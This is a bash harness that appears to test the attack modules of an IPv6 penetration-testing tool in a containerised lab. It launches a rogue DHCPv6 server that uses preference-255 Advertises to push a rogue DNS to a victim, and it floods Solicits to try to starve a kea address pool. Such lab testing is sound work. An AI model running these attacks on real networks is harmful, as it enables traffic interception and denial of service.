#!/usr/bin/env bash
# ptjanus6 DHCPv6 IMPACT tests.
#
# For each dhcpv6 module: snapshot the live server/victim state, fire the attack from the
# attacker node, re-snapshot, and assert the documented success signal actually happened
# against a REAL DHCPv6 server (kea-dhcp6) and a REAL client (ISC dhclient -6). This proves
# effect on a live target - not just that the packet was well-formed.
#
# Usage (after `sudo clab deploy -t dhcpv6.clab.yml`):  sudo bash impact.sh
#
# This harness starts kea itself so the run is reproducible from a bare deploy.
set -uo pipefail

LAB=ptjanus6-dhcpv6
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

SUBNET=2001:db8:bbbb
LEGIT_DNS=${SUBNET}::53      # DNS kea legitimately hands out
ROGUE_DNS=${SUBNET}::66      # DNS the attacker's rogue server hands out (the delta)
ROGUE_OFFER=${SUBNET}::1337  # address the rogue server leases

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# ---- helpers ---------------------------------------------------------------------------
kea_start(){   # (re)start kea with a clean lease DB on the data interface
  onsh server 'pkill -9 kea-dhcp6 2>/dev/null; sleep 1;
               mkdir -p /run/kea /var/run/kea /var/lib/kea /var/log/kea;
               rm -f /run/kea/*.pid /var/lib/kea/kea-leases6.csv*;
               : > /var/log/kea/kea-dhcp6.log'
  onbg server sh -c 'exec kea-dhcp6 -c /etc/kea/kea-dhcp6.conf > /var/log/kea/stdout.log 2>&1'
  sleep 3
}
kea_up(){ onsh server 'grep -q DHCP6_STARTED /var/log/kea/kea-dhcp6.log && echo yes || echo no'; }
# committed (state==0) leases in kea's memfile CSV = the real allocated pool
kea_leases(){ onsh server "awk -F, 'NR>1 && \$14==0{n++} END{print n+0}' /var/lib/kea/kea-leases6.csv 2>/dev/null || echo 0"; }

victim_clean(){ onsh victim 'pkill -9 -f dhclient 2>/dev/null; rm -f /run/dhclient6.pid;
                             ip -6 addr flush dev eth1 scope global 2>/dev/null'; sleep 1; }
# Force a clean INIT -> Solicit (not Confirm/Rebind) by pointing dhclient at a FRESH,
# nonexistent lease file each time; that lease file then records the lease we assert on.
# $1 = lease-file path to use/inspect.
victim_dhclient6(){ local lf=$1; onsh victim "rm -f $lf /tmp/dh.log";
                    onbg victim sh -c "exec dhclient -6 -d -lf $lf eth1 > /tmp/dh.log 2>&1"; }
victim_ns(){ local lf=$1; onsh victim "grep -i 'name-servers' $lf 2>/dev/null | grep -oE '${SUBNET}::[0-9a-f]+' | tail -1"; }
# the address the victim actually LEASED, read from the dhclient lease file (authoritative;
# the kernel interface may hold stale addresses from a previous test).
victim_leased(){ local lf=$1; onsh victim "grep -oE 'iaaddr ${SUBNET}::[0-9a-f]+' $lf 2>/dev/null | grep -oE '${SUBNET}::[0-9a-f]+' | tail -1"; }

echo "== facts =="
ATT_MAC=$(on attacker cat /sys/class/net/eth1/address | tr -d '\r')
ATT_LL=$(onsh attacker "ip -6 addr show dev eth1 scope link | grep -oE 'fe80[0-9a-f:]+' | head -1")
KEA_LL=$(onsh server  "ip -6 addr show dev eth1 scope link | grep -oE 'fe80[0-9a-f:]+' | head -1")
echo "  attacker mac=$ATT_MAC ll=$ATT_LL ; kea ll=$KEA_LL ; subnet=${SUBNET}::/64 pool=::100-::11f (32)"

echo "== baseline: start kea, let a victim lease legitimately =="
kea_start
echo "  kea started: $(kea_up)   (version/started line:)"
onsh server "grep DHCP6_STARTED /var/log/kea/kea-dhcp6.log | tail -1 | sed 's/^/    /'"
victim_clean
victim_dhclient6 /tmp/baseline.leases
sleep 6
BASE_NS=$(victim_ns /tmp/baseline.leases)
echo "  victim leased: addr=$(victim_leased /tmp/baseline.leases) dhcp6.name-servers=${BASE_NS}"
if [ "$BASE_NS" = "$LEGIT_DNS" ]; then
  ok "baseline sane: victim gets the LEGIT DNS ${LEGIT_DNS} from kea (delta target is ${ROGUE_DNS})"
else no "baseline did not yield the legit DNS ${LEGIT_DNS} (got '${BASE_NS}') - check kea"; fi
victim_clean

# ---------------------------------------------------------------- 1. rogue DHCPv6 server
# Reactive MITM: attacker sniffs client->server (udp 547) and answers Solicit with a
# Preference-255 Advertise + rogue DNS, and Request with a Reply. Pref 255 makes the
# client select the rogue immediately (RFC 8415 Sec 18.2.9), beating the legit kea server.
#
# Determinism: (a) the rogue listener is started ~3s BEFORE the victim solicits so the
# sniffer is already armed; (b) the victim is forced into a clean INIT->Solicit via a
# fresh lease file (a stale lease would make dhclient send Confirm/Rebind, which this
# reactive module does not answer). kea stays UP throughout - the rogue wins on merit.
echo "== dhcpv6-rogue-server (reactive MITM; rogue DNS ${ROGUE_DNS}, pref 255) =="
onsh attacker 'pkill -9 -f ptjanus6 2>/dev/null'; sleep 1
onbg attacker sh -c "$PT dhcpv6 rogue-server -i eth1 --attack --i-am-authorized \
   --target ${SUBNET}::/64 --dns ${ROGUE_DNS} --offer ${ROGUE_OFFER} --preference 255 \
   --timeout 30 -c 0 > /tmp/rogue.log 2>&1"
sleep 3
onsh attacker 'pgrep -f "ptjanus6 dhcpv6 rogue" >/dev/null && echo "  rogue listener armed" || echo "  [warn] rogue listener not running"'
victim_clean
victim_dhclient6 /tmp/rogue-victim.leases
sleep 6
RV_NS=$(victim_ns /tmp/rogue-victim.leases)
RV_RESOLV=$(onsh victim "grep -oE '${SUBNET}::[0-9a-f]+' /etc/resolv.conf | head -1")
echo "  victim lease dhcp6.name-servers = ${RV_NS}"
echo "  victim /etc/resolv.conf nameserver = ${RV_RESOLV}"
onsh victim "grep -i name-servers /tmp/rogue-victim.leases | tail -1 | sed 's/^/    lease: /'"
if [ "$RV_NS" = "$ROGUE_DNS" ]; then
  ok "victim accepted the ROGUE DNS ${ROGUE_DNS} (not the legit ${LEGIT_DNS}) - MITM via pref-255 Advertise"
else no "victim did NOT accept the rogue DNS (lease name-servers='${RV_NS}')"; fi
if [ "$RV_RESOLV" = "$ROGUE_DNS" ]; then
  ok "victim resolver config (/etc/resolv.conf) points at the rogue DNS ${ROGUE_DNS}"
else echo "  [info] resolv.conf nameserver='${RV_RESOLV}'"; fi
onsh attacker 'pkill -9 -f ptjanus6 2>/dev/null'
victim_clean

# ---------------------------------------------------------------- 2. DHCPv6 pool starvation
# Proactive: flood Solicits with distinct random DUIDs/IAIDs (>= pool size) to exhaust the
# server's address pool so a fresh client is denied. Success signal: kea's committed-lease
# count fills the pool AND/OR a fresh victim fails to obtain a lease, AND/OR kea logs
# NoAddrsAvail. We start from a clean pool and snapshot committed leases before/after.
echo "== dhcpv6-starvation (flood Solicits, --num 64 x3 > pool of 32) =="
kea_start   # fresh, empty pool
BEFORE=$(kea_leases)
echo "  kea committed leases BEFORE flood: ${BEFORE}"
onsh attacker "$PT dhcpv6 starvation -i eth1 --attack --i-am-authorized \
   --target ${SUBNET}::/64 --num 64 -c 3 2>&1 | grep -E 'attack:' | sed 's/^/    /'"
sleep 2
AFTER=$(kea_leases)
NOADDR=$(onsh server "grep -icE 'NoAddrsAvail|no address|ALLOC_FAIL' /var/log/kea/kea-dhcp6.log")
echo "  kea committed leases AFTER flood : ${AFTER}   (pool=32; NoAddrsAvail log hits: ${NOADDR})"
echo "  kea response to the flood (sample):"
onsh server "grep -E 'LEASE_ADVERT|LEASE_ALLOC' /var/log/kea/kea-dhcp6.log | tail -1 | sed 's/^/    /'"
# Decisive victim-facing signal: can a FRESH client still get a lease after the flood?
victim_clean
victim_dhclient6 /tmp/starve-victim.leases
sleep 7
SV_ADDR=$(victim_leased /tmp/starve-victim.leases)
SV_BOUND=$(onsh victim "grep -c 'Bound to lease' /tmp/dh.log")
echo "  fresh victim after flood: global_addr='${SV_ADDR}' bound_events=${SV_BOUND}"
POOL=32
DENIED=0; [ -z "$SV_ADDR" ] && [ "${SV_BOUND:-0}" -eq 0 ] && DENIED=1
POOLFULL=0; [ "${AFTER:-0}" -ge "$POOL" ] && POOLFULL=1
if [ "$POOLFULL" -eq 1 ] || [ "$DENIED" -eq 1 ]; then
  ok "pool exhausted: committed leases ${BEFORE}->${AFTER}/${POOL} and/or fresh victim denied a lease"
else
  no "pool NOT exhausted: committed leases ${BEFORE}->${AFTER}/${POOL}; fresh victim STILL leased '${SV_ADDR}'"
  echo "  [diagnosis] kea (RFC 8415) does 'fake allocation' on a bare Solicit: it only"
  echo "              ADVERTISES an address and commits NO lease until it receives a"
  echo "              Request (or a Solicit carrying a Rapid Commit option -> Reply)."
  echo "              The module sends Solicits only (no Request, no Rapid Commit option),"
  echo "              so it never commits a lease and cannot exhaust the pool. See the"
  echo "              dhcpv6-starvation note in labs/README.md / the module bug report."
fi
victim_clean

echo ""
echo "==================== DHCPv6 IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
